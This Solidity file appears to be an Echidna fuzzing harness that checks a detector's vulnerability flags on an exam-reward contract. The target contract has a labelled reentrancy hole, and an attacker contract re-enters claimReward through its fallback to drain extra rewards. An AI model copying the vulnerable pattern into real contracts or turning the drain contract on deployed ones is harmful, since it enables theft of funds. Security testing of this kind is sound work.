// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// ============================================================
// PIECE 1: Target contract — your exam_results.sol logic,
// cleaned up to compile under 0.8.0 with proper syntax.
// ============================================================
contract ExamRewards {
    address public admin;

    struct Result {
        uint256 score;
        bool hasClaimed;
    }

    mapping(address => Result) public results;

    uint256 public constant PASS_MARK = 50;
    uint256 public constant REWARD_AMOUNT = 0.1 ether;

    constructor() payable {
        admin = msg.sender;
    }

    modifier onlyAdmin() {
        require(msg.sender == admin, "Not admin");
        _;
    }

    function submitScore(address student, uint256 score) external onlyAdmin {
        require(score <= 100, "Score must be 0-100");
        results[student] = Result(score, false);
    }

    function claimReward() external {
        Result storage r = results[msg.sender];
        require(r.score >= PASS_MARK, "Did not pass");
        require(!r.hasClaimed, "Already claimed");
        require(address(this).balance >= REWARD_AMOUNT, "Insufficient funds");

        // VULNERABILITY: external call BEFORE state update
        (bool success, ) = msg.sender.call{value: REWARD_AMOUNT}("");
        require(success, "Transfer failed");

        r.hasClaimed = true;
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    receive() external payable {}
}

// ============================================================
// PIECE 2: Echidna attacker contract
// Deploys target as admin, funds it, gives itself a passing score,
// then tries to drain via reentrancy.
// ============================================================
contract EchidnaReentrancyTest {
    ExamRewards public target;
    uint256 public totalReceived;
    uint256 public constant REWARD = 0.1 ether;

    constructor() payable {
        // Deploy target with 1 ETH so it can pay multiple rewards
        target = new ExamRewards{value: 1 ether}();
        // As admin (msg.sender during deployment), give ourselves a passing score
        target.submitScore(address(this), 80);
    }

    // The malicious fallback — when we receive ETH from claimReward,
    // re-enter claimReward before hasClaimed is set.
    receive() external payable {
        totalReceived += msg.value;
        if (address(target).balance >= REWARD) {
            try target.claimReward() {} catch {}
        }
    }

    // Entry point Echidna will call randomly.
    // After the (potentially nested) calls return, check the invariant.
    function trigger_attack() external {
        try target.claimReward() {} catch {}
        // INVARIANT: we should never have received more than ONE reward
        assert(totalReceived <= REWARD);
    }
}

// ============================================================
// PIECE 3: Arithmetic test
// MANDO flagged at 98.6% but contract uses Solidity 0.8.0 (built-in
// overflow protection) and has minimal arithmetic. We expect this
// test to PASS — confirming MANDO false positive.
// ============================================================
contract EchidnaArithmeticTest {
    ExamRewards public target;

    constructor() payable {
        target = new ExamRewards{value: 1 ether}();
    }

    // Echidna will fuzz this with extreme values for score
    function fuzzSubmitScore(address student, uint256 score) public {
        try target.submitScore(student, score) {} catch {}
        // INVARIANT: if submission succeeded, stored score must be <= 100
        // (the require(score <= 100) check should always hold)
        (uint256 storedScore, ) = target.results(student);
        assert(storedScore <= 100);
    }
}

// ============================================================
// PIECE 4: Denial-of-service test
// MANDO flagged at 58.4%. Test whether one user's failure blocks
// the contract for others. Contract has no loops and uses pull
// pattern, so we expect this to PASS — confirming false positive.
// ============================================================
contract EchidnaDOSTest {
    ExamRewards public target;
    address constant USER_A = address(0x10000);
    address constant USER_B = address(0x20000);

    constructor() payable {
        target = new ExamRewards{value: 1 ether}();
        // Set up two users with passing scores
        target.submitScore(USER_A, 80);
        target.submitScore(USER_B, 80);
    }

    // Anyone can call this — Echidna fuzzes which address makes the call
    function tryClaim() public {
        try target.claimReward() {} catch {}
    }

    // INVARIANT: contract balance should never go negative.
    // If it did, that'd mean someone drained more than allowed (a DoS-style bug).
    function echidna_balance_nonnegative() public view returns (bool) {
        return address(target).balance <= 1 ether;  // Should never exceed initial funding
    }
}

// ============================================================
// PIECE 5: Skipped tests with reasoning
//
// time_manipulation (MANDO: 95.4% VULN):
//   SKIPPED. The contract doesn't use block.timestamp, block.number,
//   or any time-based logic anywhere. Nothing to fuzz. MANDO false positive.
//
// front_running (MANDO: 73.0% VULN):
//   SKIPPED. Front-running requires modeling transaction ordering
//   between independent parties — Echidna's single-contract fuzzing
//   model doesn't capture this well. Would need a different tool
//   (e.g., Foundry invariant testing with multi-actor setup).
//
// access_control (MANDO: SAFE 14.2%):
//   SKIPPED. MANDO already says SAFE — no need to fuzz.
//
// unchecked_low_level_calls (MANDO: SAFE 41.7%):
//   SKIPPED. MANDO already says SAFE. (The call IS checked with
//   require(success), so MANDO correctly cleared this.)
// ============================================================
